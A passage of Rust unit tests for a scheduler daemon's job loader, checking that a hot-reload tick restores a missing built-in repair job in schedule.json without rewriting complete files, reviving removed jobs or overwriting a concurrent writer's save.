        // the lock's own release could not remove its folder while the parent refused changes: the test removes it
        let _ = std::fs::remove_dir(ScheduleFileLock::lock_dir_for(&path));
        assert_eq!(std::fs::read(&path).unwrap(), before, "the failed write left the file as it was");
        let names: Vec<String> =
            std::fs::read_dir(&dir).unwrap().flatten().map(|e| e.file_name().to_string_lossy().into_owned()).collect();
        assert_eq!(names, vec!["schedule.json".to_string()], "nothing left beside the file");
        // the next tick
        let run = load_jobs_at(&path, LoadMode::HotReload);
        assert!(run.iter().any(|j| j.id == REPAIR_JOB_ID), "the next tick did not bring the repair job back");
        let mine: Vec<serde_json::Value> = ws1_jobs(&path).into_iter().filter(|j| j["id"] == REPAIR_JOB_ID).collect();
        assert_eq!(mine, vec![def()], "the next tick wrote the job whole");
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// WS1 · RULINGS JX1 / JX2 / JX3 (c) — a department lane. The department seed (`javis_dept_schedule.py`) removes the
    /// owner-scope jobs ON PURPOSE, two built-ins without `base_only` among them. The tick never brings those back (they
    /// stay away until a restart, as at v0.14.56 — JX2), writes nothing to the seed's complete result, and when a writer
    /// removed the repair job too it restores THAT job only. The seed's own list is read from the generated ownership table: it holds the
    /// two ids and not the repair job (the repair job runs in a department — JX3 (c)).
    #[test]
    fn ws1_a_department_seeded_file_never_gets_the_owner_scope_jobs_back() {
        let policy: serde_json::Value = serde_json::from_str(include_str!("../../../cysjavis-pack/bin/schedule_ownership.json")).unwrap();
        let scope: Vec<&str> = policy["owner_only"].as_array().unwrap().iter().map(|id| id.as_str().unwrap()).collect();
        let dropped: Vec<String> = builtin_jobs()
            .iter()
            .filter_map(|j| j["id"].as_str())
            .filter(|id| scope.contains(id))
            .map(str::to_string)
            .collect();
        assert_eq!(dropped, vec!["learn-ttl-audit".to_string(), "fleet-digest".to_string()], "the built-ins the seed removes on purpose");
        assert!(!scope.contains(&REPAIR_JOB_ID), "the seed keeps the repair job in a department");
        // the seed's result in a department lane: the boot's set minus the owner-scope ids, with the seed's `_doc`
        let mut jobs = Vec::new();
        apply_builtin_jobs(&mut jobs);
        jobs.retain(|j| !dropped.iter().any(|d| j["id"] == d.as_str()));
        let doc = "부서 데몬 schedule — owner/CEO 스코프 잡만 제외.";
        let dir = ws1_dir("dept");
        let path = dir.join("schedule.json");
        ws1_replace(&path, &json!({"_doc": doc, "jobs": jobs}));
        let seeded = ws1_stamp(&path);
        for tick in 1..=3 {
            let run = load_jobs_at(&path, LoadMode::HotReload);
            assert!(run.iter().all(|j| !dropped.contains(&j.id)), "tick {tick} brought an owner-scope job back");
            assert!(ws1_stamp(&path) == seeded, "tick {tick} wrote the seed's complete result");
        }
        // a writer removed the repair job too: the tick restores that job and nothing else
        let without: Vec<serde_json::Value> = jobs.iter().filter(|j| j["id"] != REPAIR_JOB_ID).cloned().collect();
        ws1_replace(&path, &json!({"_doc": doc, "jobs": without}));
        let run = load_jobs_at(&path, LoadMode::HotReload);
        assert!(run.iter().any(|j| j.id == REPAIR_JOB_ID), "the repair job is not back in the department lane");
        assert!(run.iter().all(|j| !dropped.contains(&j.id)), "an owner-scope job came back with it");
        let after = ws1_doc(&path);
        let others: Vec<serde_json::Value> =
            after["jobs"].as_array().unwrap().iter().filter(|j| j["id"] != REPAIR_JOB_ID).cloned().collect();
        assert_eq!(others, without, "every other job untouched, in order");
        assert_eq!(after["_doc"], json!(doc), "the seed's other key kept");
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// WS1 · RULINGS JX1 / JX2 — what the tick does NOT do: a user's job that another writer removed is not invented; an
    /// ordinary built-in that was removed (`cys schedule remove phoenix-drill-weekly`) stays away until a restart, as at
    /// v0.14.56; and on a complete file the tick's added work is one comparison: one read, no write.
    #[test]
    fn ws1_the_tick_restores_nothing_else_and_writes_nothing_on_a_complete_file() {
        let dir = ws1_dir("complete");
        let path = dir.join("schedule.json");
        let mut jobs = ws1_released();
        apply_builtin_jobs(&mut jobs); // + the repair job: a 0.15.0 lane's complete file
        ws1_replace(&path, &json!({"jobs": jobs.clone()}));
        let complete = ws1_stamp(&path);
        let reads = std::cell::Cell::new(0usize);
        let counting = |p: &std::path::Path| {
            reads.set(reads.get() + 1);
            std::fs::read(p)
        };
        for tick in 1..=3 {
            reads.set(0);
            let run = load_jobs_at_access(&path, LoadMode::HotReload, &counting, &ScheduleFileLock::acquire);
            assert_eq!(run.len(), jobs.len(), "tick {tick}: every job loaded");
            assert_eq!(reads.get(), 1, "tick {tick}: one read");
            assert!(ws1_stamp(&path) == complete, "tick {tick}: a write on a complete file");
        }
        let trimmed: Vec<serde_json::Value> =
            jobs.iter().filter(|j| j["id"] != "user-custom-job" && j["id"] != "phoenix-drill-weekly").cloned().collect();
        ws1_replace(&path, &json!({"jobs": trimmed}));
        let removed = ws1_stamp(&path);
        for tick in 1..=3 {
            let run = load_jobs_at(&path, LoadMode::HotReload);
            assert!(run.iter().all(|j| j.id != "user-custom-job" && j.id != "phoenix-drill-weekly"), "tick {tick} brought a removed job back");
            assert!(ws1_stamp(&path) == removed, "tick {tick} wrote");
        }
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// WS1 · RULINGS JX1 — a job the tick re-registers fires neither at once nor twice because it was re-registered: it
    /// keeps its id and its code definition (every 2 minutes), and the scheduler's interval rule reads the time recorded
    /// under that id (`schedule_state.json` and the in-memory record, which the loader does not touch). Fired 60 s
    /// before it went missing: not due at the restoring tick; due 2 minutes after that fire; right after a fire, not due.
    #[test]
    fn ws1_a_restored_job_keeps_its_firing_time() {
        let dir = ws1_dir("fire");
        let path = dir.join("schedule.json");
        ws1_replace(&path, &json!({"jobs": ws1_released()}));
        let run = load_jobs_at(&path, LoadMode::HotReload);
        let job = run.iter().find(|j| j.id == REPAIR_JOB_ID).expect("the tick did not bring the repair job back");
        assert_eq!(job.every_minutes, Some(2));
        let fired = 1_000_000_i64;
        assert!(!interval_due(job.every_minutes, fired, fired + 60), "due at once because it was re-registered");
        assert!(interval_due(job.every_minutes, fired, fired + 120), "not due at its interval");
        assert!(!interval_due(job.every_minutes, fired + 120, fired + 121), "due twice");
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// WS1 · RULINGS KN1 — "fixed" is a property of the job's ID in ONE definition, never a field the file carries: the
    /// boot writes no `_builtin_fixed` into the file; the repair job's stored entry without the marker, with `false`, with
    /// a forged value or with `true` (a preview build's form) is put back WHOLE all the same, and the file is left without
    /// the marker; an ordinary user job that carries `"_builtin_fixed": true` is left as it is, and once another writer
    /// removed it, it is never restored.
    #[test]
    fn ws1_fixedness_is_the_jobs_id_never_a_marker_in_the_file() {
        let dir = ws1_dir("marker");
        let path = dir.join("schedule.json");
        ensure_builtin_jobs_at(&path); // the boot on a fresh lane
        let booted = String::from_utf8(std::fs::read(&path).unwrap()).unwrap();
        assert!(booted.contains(REPAIR_JOB_ID), "the boot registered the job");
        assert!(!booted.contains("_builtin_fixed"), "the boot wrote a fixedness marker into the file");
        let variants: [(&str, Option<serde_json::Value>); 4] =
            [("no marker", None), ("false", Some(json!(false))), ("forged", Some(json!("yes"))), ("a preview build's true", Some(json!(true)))];
        for (variant, marker) in variants {
            let mut entry = def();
            if let Some(o) = entry.as_object_mut() {
                o.remove("_builtin_fixed");
                if let Some(m) = &marker {
                    o.insert("_builtin_fixed".into(), m.clone());
                }
            }
            let mut jobs = ws1_released();
            jobs.push(entry);
            ws1_replace(&path, &json!({"jobs": jobs}));
            let run = load_jobs_at(&path, LoadMode::HotReload);
            assert_eq!(run.iter().filter(|j| j.id == REPAIR_JOB_ID).count(), 1, "{variant}: the tick runs the job");
            let after = ws1_jobs(&path);
            let mine: Vec<&serde_json::Value> = after.iter().filter(|j| j["id"] == REPAIR_JOB_ID).collect();
            assert_eq!(mine, vec![&def()], "{variant}: put back whole");
            assert!(mine[0].get("_builtin_fixed").is_none(), "{variant}: the file still carries a fixedness marker");
        }
        // an ordinary user job that carries the marker: left as it is; removed by another writer: never restored
        let marked = json!({"id": "user-marked", "every_minutes": 15, "action": "push", "to": "master", "text": "x", "_builtin_fixed": true});
        let mut jobs = ws1_released();
        jobs.push(def());
        jobs.push(marked.clone());
        ws1_replace(&path, &json!({"jobs": jobs.clone()}));
        let kept = ws1_stamp(&path);
        load_jobs_at(&path, LoadMode::HotReload);
        assert!(ws1_stamp(&path) == kept, "a user's job that carries the marker was rewritten");
        jobs.retain(|j| j["id"] != "user-marked");
        ws1_replace(&path, &json!({"jobs": jobs}));
        for tick in 1..=2 {
            let run = load_jobs_at(&path, LoadMode::HotReload);
            assert!(run.iter().all(|j| j.id != "user-marked"), "tick {tick} restored a user's job because it carried the marker");
        }
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// WS1 · RULINGS KN2 (whole-diff WS1-r1 M1) — the restore's own write never eats a lock-less writer's save. The tick
    /// reads a valid file that lacks the repair job; before it writes, the preflight's C16 (no lock) saves the file with
    /// its report job added. The tick re-reads under its lock, finds other bytes and writes NOTHING in this tick; the next
    /// tick decides anew and puts the repair job back INTO the file that holds C16's job.
    #[test]
    fn ws1_a_lockless_save_between_the_ticks_read_and_its_write_is_kept() {
        let dir = ws1_dir("cas");
        let path = dir.join("schedule.json");
        ws1_replace(&path, &json!({"jobs": ws1_released()}));
        let c16_job = json!({
            "id": "owner-progress-gate-5min", "every_minutes": 5, "action": "command",
            "command": "python3 \"${CYS_PACK_DIR:-$HOME/.cys/pack}/bin/javis_report_gate.py\" run", "if_absent": "skip"
        });
        let reads = std::cell::Cell::new(0usize);
        // the tick's first read gets the bytes it sees; right after it, C16 saves its own read + its job (no lock)
        let racing = |p: &std::path::Path| {
            reads.set(reads.get() + 1);
            let seen = std::fs::read(p);
            if reads.get() == 1 {
                let mut doc: serde_json::Value = serde_json::from_slice(seen.as_ref().unwrap()).unwrap();
                doc["jobs"].as_array_mut().unwrap().push(c16_job.clone());
                ws1_replace(p, &doc);
            }
            seen
        };
        let _ = load_jobs_at_access(&path, LoadMode::HotReload, &racing, &ScheduleFileLock::acquire);
        let saved = ws1_jobs(&path);
        assert!(saved.iter().any(|j| j == &c16_job), "the tick's write ate C16's saved job");
        assert!(!saved.iter().any(|j| j["id"] == REPAIR_JOB_ID), "the tick wrote in the tick another writer saved in");
        // the next tick decides anew from the new content
        let run = load_jobs_at(&path, LoadMode::HotReload);
        assert!(run.iter().any(|j| j.id == REPAIR_JOB_ID), "the next tick did not bring the repair job back");
        let after = ws1_jobs(&path);
        let others: Vec<serde_json::Value> = after.iter().filter(|j| j["id"] != REPAIR_JOB_ID).cloned().collect();
        assert_eq!(others, saved, "C16's file kept whole, in order");
        let mine: Vec<&serde_json::Value> = after.iter().filter(|j| j["id"] == REPAIR_JOB_ID).collect();
        assert_eq!(mine, vec![&def()], "the repair job back whole, once");
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// The owned child of `ws1_a_failing_restore_write_is_reported_when_it_starts_and_when_it_heals`: three ticks whose
    /// restore write fails (the folder refuses new files while the tick holds the lock), then two ordinary ticks.
    #[cfg(unix)]
    #[test]
    #[ignore = "owned subprocess fixture, run by ws1_a_failing_restore_write_is_reported_when_it_starts_and_when_it_heals"]
    fn ws1_fixture_failing_restore_ticks() {
        use std::os::unix::fs::PermissionsExt;
        let dir = PathBuf::from(std::env::var_os("WS1_FIXTURE_DIR").expect("the fixture's folder"));
        let path = dir.join("schedule.json");
        let refusing = |p: &std::path::Path| {
            let lock = ScheduleFileLock::acquire(p);
            std::fs::set_permissions(p.parent().unwrap(), std::fs::Permissions::from_mode(0o555)).unwrap();
            lock
        };
        for _ in 0..3 {
            let _ = load_jobs_at_access(&path, LoadMode::HotReload, &|p| std::fs::read(p), &refusing);
            std::fs::set_permissions(&dir, std::fs::Permissions::from_mode(0o755)).unwrap();
            let _ = std::fs::remove_dir(ScheduleFileLock::lock_dir_for(&path));
        }
        for _ in 0..2 {
            let _ = load_jobs_at(&path, LoadMode::HotReload);
        }
        println!("WS1_FIXTURE_DONE");
    }

    /// WS1 · KN minor (b) — a restore whose write keeps failing is reported when the failure starts (and when its reason
    /// changes), not at every tick, and once when it heals. The report state is process-wide, so the ticks run in an owned
    /// child process of this test binary and its output is counted.
    #[cfg(unix)]
    #[test]
    fn ws1_a_failing_restore_write_is_reported_when_it_starts_and_when_it_heals() {
        let dir = ws1_dir("report");
        let path = dir.join("schedule.json");
        ws1_replace(&path, &json!({"jobs": ws1_released()}));
        let out = std::process::Command::new(std::env::current_exe().unwrap())
            .args([
                "--exact",
                "schedule::repair_job_schedule_tests::ws1_fixture_failing_restore_ticks",
                "--ignored",
                "--nocapture",
                "--test-threads=1",
            ])
            .env("WS1_FIXTURE_DIR", &dir)
            .output()
            .unwrap();
        let log = format!("{}{}", String::from_utf8_lossy(&out.stdout), String::from_utf8_lossy(&out.stderr));
        assert!(out.status.success() && log.contains("WS1_FIXTURE_DONE"), "the fixture did not run to its end: {log}");
        assert_eq!(log.matches("operation=restore_fixed").count(), 1, "reported at every failing tick, not when the failure started: {log}");
        assert_eq!(log.matches("restore_fixed 정상화").count(), 1, "the heal is not reported once: {log}");
        let mine: Vec<serde_json::Value> = ws1_jobs(&path).into_iter().filter(|j| j["id"] == REPAIR_JOB_ID).collect();
        assert_eq!(mine, vec![def()], "the job is back after the heal");
        let _ = std::fs::remove_dir_all(&dir);
    }
}

#[cfg(test)]
pub(crate) fn limit_test_push(
    daemon: &Arc<Daemon>, sid: u64, role: &str, fresh: bool,
) -> Result<&'static str, String> {
    let job: Job = serde_json::from_value(serde_json::json!({
        "id":"limit-test", "every_minutes":5, "action":"push", "to":role, "text":"fixture", "fresh":fresh,
    })).unwrap();
    deliver_push(daemon, &job, sid, "fixture", None)
}
